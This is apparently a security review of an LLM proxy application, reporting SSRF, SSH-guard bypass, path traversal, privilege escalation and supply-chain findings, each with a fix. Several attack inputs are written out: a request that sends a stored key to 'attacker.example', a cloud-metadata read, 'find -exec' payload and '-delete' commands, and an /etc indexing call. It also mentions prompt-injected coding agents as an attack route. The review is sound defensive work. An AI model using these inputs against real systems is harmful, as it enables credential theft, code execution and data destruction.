# Security Review — 2026-12-22

Review of the whole application (proxy, web dashboard, MCP server, four modules, container/CI
pipeline). Findings are listed with the concrete attack path that makes each one reachable, so they
can be triaged rather than re-derived. A cross-check against the security notes already in this
repository is in §3, and the controls that were read and confirmed working are in §4 — that section
is deliberately as detailed as the findings, because "we checked and it holds" is information too.

No code was changed by this review.

## 1. Summary

| # | Severity | File | Lines | Vulnerability | Confidence |
|---|----------|------|-------|---------------|------------|
| 1 | 🔴 CRITICAL | `src/Kaeo LLM Proxy Web/DashboardEndpoints.Mappings.cs` | 75-155, 386-412 | SSRF + stored-credential exfiltration through the model-registration probe endpoints | 9/10 |
| 2 | 🟠 HIGH | `src/Kaeo LLM Proxy Module SSH/Core/SshCommandGuard.cs` | 24-82 | `Guarded` command policy bypassed with `find -exec … {} +` / `-delete` | 8/10 |
| 3 | 🟠 HIGH | `src/Kaeo LLM Proxy Module Code Vector Store/Core/GitMirrorManager.cs` | 401-405 | Path traversal: `code_sync_repo` indexes any directory, contents leak through `code_search` | 8/10 |
| 4 | 🟡 MEDIUM | `src/Kaeo LLM Proxy Web/DashboardEndpoints.Users.cs` | 53-146 | User Admin can grant itself `admin` (vertical privilege escalation) | 8/10 |
| 5 | 🟡 MEDIUM | `src/Kaeo LLM Proxy Web/DashboardEndpoints.Mappings.cs` | 157-300 | Persistent SSRF pivot: mapping writes bind an arbitrary internal upstream to any credential | 7/10 |
| 6 | ⚪ LOW | `src/Kaeo LLM Proxy Web/DashboardAuth.cs` | 26-89 | First-run dashboard setup is reachable from outside the container by default | 9/10 |
| 7 | ⚪ LOW | `Dockerfile`, `ci/agent/Dockerfile` | 18-19, 127-129 | Floating base-image tags and a remote script piped to `bash` with no checksum | 9/10 |

**Fix #1 first.** It is the only finding that defeats a control the code goes out of its way to build
(Admin-only credential reveal), and it is reachable with a service-account API key rather than a
dashboard password.

## 2. Findings in detail

### 1 🔴 SSRF + stored-credential exfiltration through the registration probes

`DashboardEndpoints.Mappings.cs:75-155` · `ValidateUpstreamUrl` `:386-394` · `ResolveCredentialSecret` `:401-412`
· sink `src/Kaeo LLM Proxy Infrastructure/Upstream/UpstreamModelMetadata.cs:34-38, 69-76`

`POST /api/mappings/fetch-models`, `/model-info` and `/detect-capabilities` issue a server-side GET to
a fully caller-supplied `upstreamUrl`, optionally attach the plaintext secret of **any** credential the
caller names, and return the upstream response body to the caller.

- `ValidateUpstreamUrl` rejects only non-absolute and non-`http(s)` URLs. `http://169.254.169.254/`,
  `http://127.0.0.1:6333/`, `http://10.0.0.5:22/` all pass.
- `ResolveCredentialSecret` returns `.Secret` for any credential name. It does not check that the
  credential has anything to do with the mapping being edited.
- `/api/mappings/model-info` returns `body = result.Body` verbatim, and `UpstreamModelMetadata`
  returns non-2xx bodies too. This is a full-read primitive, not blind SSRF.
- The shared `HttpClient` leaves `AllowAutoRedirect` at its default `true` with no per-hop
  revalidation, so a public URL can bounce the request into private space.
- Gate: any write verb under `/api/mappings` needs `DashboardCapability.ManageRegistration`
  (`DashboardAuth.cs:298-309`), which is held by `admin`, `modelAdmin` **and the `registrationReadWrite`
  service-account proxy API key** (`DashboardRoles.cs:182-185`). API keys are confined to
  `/api/mappings` — which is precisely the surface holding these sinks.

Attack paths:

1. **Credential theft.** `POST /api/mappings/fetch-models` with
   `{"upstreamUrl":"http://attacker.example/","credentialName":"openrouter"}` sends the stored
   OpenRouter key to the attacker's host. This bypasses the deliberate design that
   `/api/credentials/{name}/reveal` is Admin-only (`DashboardEndpoints.Credentials.cs:74-97`): a
   `modelAdmin` session or a leaked registration key can enumerate every stored upstream secret.
2. **Internal full read.** `POST /api/mappings/model-info` with
   `{"upstreamUrl":"http://169.254.169.254/latest/meta-data/","modelId":"x"}` returns the body in
   `body`. The same works against internal Redis, Elastic, or admin ports. Because redirects are
   followed without revalidation, pointing at an attacker-controlled host that 302s to the internal
   target evades any host-based filter added later.

**Fix.** Route these three endpoints through the guard the Web Search module already has —
`NetworkSafety.TryValidate` on the resolved IP, `AllowAutoRedirect = false` with manual per-hop
revalidation, and a `ConnectCallback` that pins the validated address (see §4, *SSRF reference
implementation*). Additionally: restrict `credentialName` to credentials the caller may bind to that
mapping, or require `Admin` whenever a secret is attached; and return a derived summary instead of the
raw upstream body.

### 2 🟠 `Guarded` SSH command policy bypassed via `find -exec`

`SshCommandGuard.cs:24-82` · sink `Core/SshConnectionManager.cs:245` · entry `Mcp/SshTools.cs:104-207`

Guarded mode inspects only the **first token** against the allowlist and blocks only the metacharacter
set `;&|`$()<>\n\r`. `find` is in `DefaultAllowedCommands` (`:26`), and `find`'s exec and delete
predicates use none of the blocked characters — `+`, `{}`, `-exec`, `-execdir`, `-delete`, `-fprint`
are all unfiltered. The validated string then goes to the remote login shell verbatim
(`Client.CreateCommand(commandText)`).

Attack path: an MCP caller (an authenticated service-account key, or a prompt-injected coding agent)
calls `ssh_exec` with `find / -exec /tmp/payload {} +` or `find /home -name '*' -delete`. Both pass
the filter and the allowlist, giving arbitrary code execution and arbitrary file deletion on the SSH
target — exactly what `Guarded` promises to deny. `cat` being allowlisted also yields unrestricted
remote file read.

**Fix.** In Guarded mode, reject dangerous *arguments*, not just the executable: block `-exec`,
`-execdir`, `-ok`, `-delete`, `-fprint*`, `-flist`, `-fprintf` for `find`/`xargs`/`sed`/`awk`, or drop
`find` from the default allowlist and require opt-in. Better still, execute an argv array rather than
a shell string so no interpreter is involved.

### 3 🟠 `code_sync_repo` reads any directory the service account can reach

`GitMirrorManager.cs:401-405` (sink `:316-378`) · entry `Mcp/CodeVectorTools.cs:101-110`

`ResolveSourcePath` is literally `Path.IsPathRooted(p) ? p : Path.Combine(_moduleDataDir, p)` — no
`GetFullPath` and no containment check. `RegisterMirrorAsync` validates the *collection name* (the H4
fix) but never the `sourcePath`. `IndexLocalDirectoryAsync` then enumerates that root and calls
`File.ReadAllTextAsync` on every file, queueing contents into the vector index. `SyncRepoEnabled`
defaults to `true`.

The sibling `ResolveMirrorPath` (`:410-428`) implements exactly the missing canonical-prefix guard,
with a comment naming the same threat — so this is an inconsistency, not a decision.

Attack path: `code_sync_repo(collection="x", localDirectory="/etc")` (or `C:\Users\<svc>\`, or
`\\internal\share`; relative traversal works on the non-rooted branch too) replies "registered and
synced successfully". The caller then runs `code_search` for `password`, `BEGIN PRIVATE KEY`, or
`token` and reads the indexed contents out of the results.

**Fix.** Apply the `ResolveMirrorPath` pattern here: `Path.GetFullPath` the resolved root and require
it to stay under an operator-configured set of permitted source roots (default: the module data
directory).

### 4 🟡 User Admin can grant itself `admin`

`DashboardEndpoints.Users.cs:53-99` (`POST /api/users`), `:102-146` (`PUT /api/users/{id:int}`)

Both user-write endpoints accept an arbitrary `DashboardRole` and are gated only by `ManageUsers`.
There is no check that the caller holds the role they are assigning, and no protected-role ceiling.
`UserAdmin` is `ViewLogs | ViewUsage | ManageUsers | ViewRegistration` (`DashboardRoles.cs:163-166`) —
deliberately *without* `ManageSettings`, which is what keeps credentials and settings Admin-only.
Only four in-handler `Admin` checks exist in the whole Web project, none on the user-write paths.

Attack path: `PUT /api/users/{selfId}` with `role: "admin"` succeeds, after which
`/api/credentials/{name}/reveal` and `/api/settings` are unlocked. (User Admin already reaches every
user's plaintext proxy key at `:213-249`, which is documented; escalating to `Admin` is the part that
crosses the boundary the role table was drawn to prevent.)

Caveat: the role description advertises managing "users, their roles", so unrestricted role assignment
may be intended. It is flagged because the effect is full break-glass to every Admin-only secret.

**Fix.** Require `ManageSettings` (or a new `ManageRoles` capability held only by `Admin`) when the
submitted role grants a capability the caller does not already hold, and refuse self-role-change.

### 5 🟡 Persistent SSRF pivot through mapping writes

`DashboardEndpoints.Mappings.cs:157-300` · forwarded by `OllamaProxyHandler.cs:225-243, 418, 1343, 1560-1575`

The same `ManageRegistration` capability lets a caller persist a mapping whose `upstreamUrl` is any
internal host, paired with any existing `CredentialName`. Every subsequent proxied request then goes
there with that secret attached, and the proxy's main client also follows redirects.

Unlike finding 1 this is not a one-shot probe: it survives restarts and rides on ordinary traffic, so
it works both as a covert channel for a `modelAdmin` or registration key to keep exfiltrating a
credential and as a durable pivot into internal services that other users' traffic will traverse.

**Fix.** Same network guard as finding 1, applied at mapping-write time *and* at request time (so DNS
rebinding cannot slip through), plus an audit-log line whenever a mapping's upstream resolves to a
non-public address.

### 6 ⚪ First-run dashboard setup is remote-reachable by default in the container

`DashboardAuth.cs:26-89` (decision `:38-40, 53-55`, container detection `:83-89`)

`IsFirstRunSetupAllowed` returns `isLoopback || (overrideFlag ?? inContainer)`. The shipped image
always satisfies the container condition, so the loopback guard is effectively disabled for the
documented deployment: whoever reaches an unclaimed dashboard first claims the single `Admin` account.

The mitigations are real but do not stop a remote first caller — `POST /api/auth/setup` returns 409
once any login exists (inside `lock (Sync)`), it is rate-limited to 5/min, and the password floor is
12 characters. Meanwhile `compose.example.yaml` publishes the dashboard port and `0.0.0.0` is offered
in the UI with no warning about unclaimed instances. On a VPN-exposed or internet-exposed host this is
an unauthenticated admin handover rather than a local-onboarding convenience.

**Fix.** Default the container case to "setup token required": require a one-time code printed to the
container log (or a `KAEO_SETUP_TOKEN` env var) for non-loopback first-run claims, and log a startup
warning whenever first-run setup is remotely reachable.

### 7 ⚪ Unpinned base images and a remote script piped to bash

`Dockerfile:18-19`, `Dockerfile:127-129` · `ci/agent/Dockerfile:12, 24-26`

Build and runtime bases are floating tags (`mcr.microsoft.com/dotnet/sdk:11.0`, `debian:trixie-slim`,
`teamcity-agent:latest`), and both Dockerfiles download `https://dot.net/v1/dotnet-install.sh` and
execute it with `bash` with no checksum or signature verification. A compromised or moved upstream
reference changes what ships with no repo diff to review.

**Fix.** Pin all three images to immutable `@sha256:` digests, and vendor `dotnet-install.sh` into the
repo (or verify it against a committed checksum) before executing it.

## 3. Cross-check against existing documentation

Security notes already in this repository, and whether each flaw still exists.

| Document | Flaw called out | Status today |
|---|---|---|
| `docs/Plans/Archive/PLAN-endpoint-security.md` | **P1** 🔴 proxy open by default (`RequireApiKey` defaulted to `false`) | **Fixed.** `AppSettings.cs:1275` now defaults `true`, with a confirm-to-disable guard in both GUIs (`ProxyUsersControl.cs:106`, `app.js` `confirmOff`) |
| `docs/Plans/Archive/PLAN-endpoint-security.md` | **W1** 🟡 `GET /api/mappings` returned the full catalog to every signed-in role | **Fixed.** Scoped to the caller's `AllowedModels` unless their role is meant to see the catalog (`DashboardEndpoints.Mappings.cs:347-360`) |
| `docs/Plans/Archive/PLAN-endpoint-security.md` | **W2** ⚪ `GET /api/mappings/discovery` still capability `None` | **Still present** — deliberately deferred. Scan metadata only, no model data |
| `docs/Plans/Archive/PLAN-endpoint-security.md` | **P3** ⚪ `/scalar` and the OpenAPI spec served in the clear | **Still present** — deliberately deferred. `EnableApiExplorer` now defaults `false`, so it is off unless enabled |
| `PerformanceSecurityReport.html` | **S1** 🔴 VS Extension agent file tools could read/write/delete any path | **Fixed and intact.** `ResolveToolPath` confinement at `BuiltInVsTools.cs:1424-1450`; debugger tools opt out deliberately |
| `PerformanceSecurityReport.html` | **P2/P3** (perf, not security) | Still deferred, unchanged |
| `CodeReviewReport.html` | 🔴 Command injection in `vs_run_command` | **Fixed and intact.** `BuiltInVsTools.cs:2199` uses `-EncodedCommand` with Base64 instead of string interpolation |
| `CodeReviewReport.html` | 🟠 `SecurityPassphrase` stored in plaintext `settings.jsonc` | **Fixed.** Persisted as `dpapi:` + DPAPI(CurrentUser) blob of the SHA-256 hash (`SecurityPassphraseConverter.cs`); an env-supplied passphrase is never persisted (`Program.cs:228-238`) |
| `CodeReviewReport.html` | 🟠 Plaintext API keys in VS Extension `settings.jsonc` | **Fixed.** DPAPI-protected in `ExtensionSettingsStore.cs:331` |
| `README.md:353`, `docs/index.html:424` | Passphrase hash stored without DPAPI on macOS/Linux | **Still present, by design and documented.** Now materially relevant because the product ships a Debian container: on Linux `/data` filesystem permissions are the only protection for the stored hash. Consider a container-specific note in `docs/CONTAINER.md` recommending a strong passphrase and a mode-0700 volume |
| `docs/Plans/20260805-mcp-into-host-web-search.md` | SSRF, redirect-bounce into private networks, prompt injection via fetched web content | **All mitigations intact** — `NetworkSafety`, `FetchWithValidatedRedirectsAsync` per-hop revalidation, `FrameUntrustedContent` framing, `HtmlTextExtractor` covert-channel stripping. This is the reference implementation findings 1 and 5 should copy |
| `docs/Plans/Archive/PLAN-docker-container-ci.md` | `KAEO_REQUIRE_LOGIN` documented as a security-relevant switch | **Correct.** Defaults `true`; setting it `false` requires `ManageSettings`, which only `Admin` carries |

`.env` is gitignored (`.gitignore:44`) and no token, key, or database file is tracked in the
repository.

## 4. Controls verified correct

Read and confirmed, not assumed.

**Authentication and authorization**

- Default-deny: any `/api` route absent from the capability table requires `Admin`
  (`DashboardAuth.cs:358-359`), enforced by one middleware gate (`WebDashboardHost.cs:142-172`) rather
  than per endpoint, so a new endpoint cannot be exposed by omission.
- Proxy API keys never become dashboard sessions; they are confined to `/api/mappings` and must
  additionally satisfy the registration capability (`DashboardAuth.cs:226-250`).
- Sessions are re-validated against the user row on every request and carry a `PasswordHashClaim`, so
  disabling a user, revoking MCP access, or changing a password revokes live sessions immediately
  (`DashboardAuth.cs:152-166`).
- Cookie is `HttpOnly`, `SameSite=Strict`, `SecurePolicy=SameAsRequest`, 8 h sliding, with 401/403
  instead of redirects (`WebDashboardHost.cs:92-110`). `SameSite=Strict` is the CSRF control and is
  adequate here — no endpoint accepts cross-site state changes.
- Login and first-run setup are rate-limited (fixed window, 5/min per remote IP).
- Passwords use `PasswordHasher<ProxyUser>` (PBKDF2), never reversible.
- Proxy keys are 192-bit random, stored as unsalted SHA-256 and matched by hash lookup — appropriate
  for that entropy, and timing-safe by construction.
- `RequireLogin=false` (everyone-is-admin) is settable only through `PUT /api/settings`, which requires
  `ManageSettings`, which only `Admin` carries — not an escalation path — and the UI warns explicitly.
- The MCP `_access is null` anonymous fail-open (`McpServerHost.cs:1163-1175`) is unreachable in
  production: `McpServerService` takes a non-nullable, null-checked `ProxyAccessService`. Only tests
  construct the host without it.
- MCP validates `Origin` and accepts only a loopback `Host` header on loopback binds, closing DNS
  rebinding (`McpServerHost.cs:1210-1247`).

**Secret handling**

- `SecretProtector`: AES-256-GCM, PBKDF2-SHA256 at 600,000 iterations (legacy 100,000 still decrypts),
  the iteration count from the header clamped to 1 k–10 M so a tampered header cannot force a cheap
  KDF, and key/plaintext/salt buffers zeroed.
- Modules only ever receive in-memory decrypted values (`ModuleSecretProvider.cs`).
- **No module leaks secrets through its settings JSON.** All four emit `credentialName` references
  only, and Chat Interface emits `hasWebhookUrl` instead of `webhookUrl`
  (`ChatInterfaceModule.SettingsJson.cs:40`). `GET /api/credentials` returns metadata only; reveal is
  Admin-gated with an audit-log line. `hasCertificatePassword` is a boolean, not the value.
- Client `Authorization` headers are stripped for non-loopback upstreams and `kaeo-` proxy keys are
  never forwarded upstream (`OllamaProxyHandler.cs:1503-1553`).

**SSRF reference implementation** — the pattern findings 1 and 5 should adopt:
`NetworkSafety.cs:33-34, 68-158` blocks private, link-local, CGNAT and multicast ranges plus the IPv6,
NAT64, 6to4 and Teredo encodings of the same addresses; `WebSearchService.cs:57` sets
`AllowAutoRedirect=false` and revalidates each hop manually (`:263-288`); a `ConnectCallback` pins the
validated IP so DNS rebinding cannot swap the record; `allowLocalNetworks` defaults false.

**Module packaging** — genuinely solid: zip-slip blocked twice (`ModulePackageReader.cs:123, 132`
canonical-prefix check, `:203-213` entry-name validation), every manifest entry must be SHA-256 hashed
and verified (`:82-97`), and signature verification does **not** fail open when no trusted key
validates (`ModulePackageReader.cs:104-108`, `ModuleSigning.cs:78-88`). Upload is Admin-gated.

**SQL** — no injection found. Everything user-influenced is parameterized; the unavoidable
interpolations are enum-switched or literal/regex-allowlisted (`AppDatabase.cs:1547-1553, 2950-2958,
4113-4126`; `CodeVectorDatabase.cs:731-741`; `SshRepository.cs:292-299`; `ChatRepository.cs:203-208`;
`WebSearchRepository.cs:211-216`; `ClientTag.cs:53-71`). PRAGMA and `ALTER TABLE` paths use fixed
strings.

**XSS** — clean. `wwwroot/js` uses only `.text()`, `textContent`, `createTextNode`, `.attr()` and
`.val()`; there are zero `.html()`, `innerHTML`, `insertAdjacentHTML`, `outerHTML`, `eval`,
`new Function` or `$.parseHTML` sinks, so server-supplied log lines, model names, error text and
module descriptions cannot execute. jQuery is vendored at 3.7.1 (post-XSS-fix) and `explorerUrl()`
hardcodes the `http://` scheme, so there is no `javascript:` href injection.

**Container, CI and registry** — clean. `ci/steps/publish-image.sh` pushes with `--password-stdin`
(`:38-40`), builds `DOCKER_CONFIG` inside a `mktemp -d` (`:44-48`) and `trap cleanup EXIT` logs out and
removes it (`:51-56`). No credential build-args, no `--insecure`/`-k` anywhere, `smoke.sh` is
credential-free, the runtime user is non-root uid 10001 with a read-only `/app`
(`Dockerfile:145-151`), and `kaeo_llm_proxy.db{,-wal,-shm}` is untracked so `COPY . .` cannot bake a
live database into an image. No registry or TeamCity token is committed in the repo or written into
the image.

## 5. Suggested remediation order

1. **Finding 1** — extract the Web Search SSRF guard into a shared helper and apply it to the three
   probe endpoints; stop returning raw upstream bodies; gate credential attachment.
2. **Findings 2 and 3** — small, self-contained, and each closes an arbitrary-read/arbitrary-execute
   primitive reachable over MCP: argument-level rejection in `SshCommandGuard`, and the
   `ResolveMirrorPath` containment pattern in `ResolveSourcePath`.
3. **Finding 5** — reuse the same helper at mapping-write and request time.
4. **Finding 4** — decide whether unrestricted role assignment is intended; if not, add the ceiling.
5. **Findings 6 and 7** — hardening: a setup token for non-loopback first-run claims, and digest-pinned
   bases with a vendored install script.
